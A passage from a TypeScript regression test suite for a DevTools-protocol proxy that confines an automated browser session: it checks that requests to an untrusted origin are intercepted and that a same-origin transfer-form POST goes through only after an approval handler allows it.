      expect(trace!.slice(0, 6)).toEqual([
        'Page.enable',
        'Network.enable',
        'Runtime.enable',
        'Runtime.addBinding',
        'Page.addScriptToEvaluateOnNewDocument',
        'Fetch.enable',
      ]);
      expect(trace![trace!.length - 1]).toBe('Runtime.runIfWaitingForDebugger');

      // Allow popup resources to attempt loading; verify Fetch interception blocked evilOrigin <img>
      await new Promise((r) => setTimeout(r, 200));
      expect(evilHits.length).toBe(beforeEvilCount);
    } finally {
      await pageClient.close();
    }
  });

  it('routes tainted same-origin form POST through ApprovalGate (APPROVE allows, DENY blocks)', async () => {
    let allowNextPost = false;
    let promptCount = 0;

    // Stop the suite-level mitmServer first so only gatedServer mediates Chromium targets.
    if (mitmServer !== null) {
      await mitmServer.stop();
      mitmServer = null;
    }

    const now = Date.now();
    const gatedServer = new CapDomMitmServer({
      upstreamHttpUrl: chromeHttpUrl,
      listenPort: 0,
      token: {
        taskId: 'step-up-test',
        issuedAtMs: now - 1000,
        expiresAtMs: now + 3_600_000,
        pinnedEntities: [],
        originGrants: new Map([
          [
            trustedOrigin,
            {
              origin: trustedOrigin,
              trustTier: 'TRUSTED_ORIGIN',
              allowedMethods: new Set(['GET', 'HEAD', 'POST']),
              allowedDomMutations: new Set([
                'NAVIGATE',
                'FORM_SUBMIT_SAME_ORIGIN',
                'CLICK_READ_ONLY',
              ]),
              allowedPassiveAssetHosts: new Set(),
            },
          ],
        ]),
        webMcpScopes: new Map(),
        maxTaintedQueryBytes: 128,
        strictNavigationConfinement: true,
      },
      auditLogPath: path.join(tempDir, 'stepup-audit.jsonl'),
      approvalHandler: async () => {
        promptCount++;
        return allowNextPost;
      },
    });

    await gatedServer.start();
    try {
      const ver = await fetchJson<{ webSocketDebuggerUrl: string }>(
        `${gatedServer.httpBaseUrl}/json/version`,
      );
      const client = await RegressionCdpClient.connect(ver.webSocketDebuggerUrl);
      try {
        const createRes = await client.send('Target.createTarget', {
          url: 'about:blank',
        });
        const targetId = createRes.result?.targetId as string;
        const attachRes = await client.send('Target.attachToTarget', {
          targetId,
          flatten: true,
        });
        const sid = attachRes.result?.sessionId as string;

        await client.send('Page.enable', undefined, sid);
        await client.send('DOM.enable', undefined, sid);
        await client.send('Page.navigate', { url: `${trustedOrigin}/transfer-form` }, sid);

        await waitForCondition(
          () => gatedServer.getSessionRegistry().getCurrentOrigin(sid) === trustedOrigin,
        );
        await new Promise((r) => setTimeout(r, 150));

        const clickGo = async (): Promise<void> => {
          const doc = await client.send('DOM.getDocument', { depth: 4 }, sid);
          const rootId = (doc.result?.root as { nodeId?: number })?.nodeId;
          const q = await client.send('DOM.querySelector', { nodeId: rootId, selector: '#go' }, sid);
          const box = await client.send('DOM.getBoxModel', { nodeId: q.result?.nodeId }, sid);
          const c = (box.result?.model as { content?: number[] })?.content ?? [];
          const x = ((c[0] ?? 0) + (c[4] ?? 0)) / 2;
          const y = ((c[1] ?? 0) + (c[5] ?? 0)) / 2;
          await client.send('Input.dispatchMouseEvent', { type: 'mousePressed', x, y, button: 'left', clickCount: 1 }, sid);
          await client.send('Input.dispatchMouseEvent', { type: 'mouseReleased', x, y, button: 'left', clickCount: 1 }, sid);
        };

        // 1. Denied by ApprovalGate -> zero POST reached trustedServer
        allowNextPost = false;
        const beforePosts = trustedPostBodies.length;
        await clickGo();
        await waitForCondition(() => promptCount >= 1);
        await new Promise((r) => setTimeout(r, 150));
        expect(trustedPostBodies.length).toBe(beforePosts);

        // 2. Navigate back and approve -> POST reaches trustedServer
        await client.send('Page.navigate', { url: `${trustedOrigin}/transfer-form` }, sid);
        await waitForCondition(
          () => gatedServer.getSessionRegistry().getCurrentOrigin(sid) === trustedOrigin,
        );
        await new Promise((r) => setTimeout(r, 150));
        allowNextPost = true;
        await clickGo();
        await waitForCondition(() => trustedPostBodies.length === beforePosts + 1);
        expect(promptCount).toBeGreaterThanOrEqual(2);

        await client.send('Target.closeTarget', { targetId });
      } finally {
        await client.close();
      }
    } finally {
      await gatedServer.stop();
    }
  }, 15_000);
});
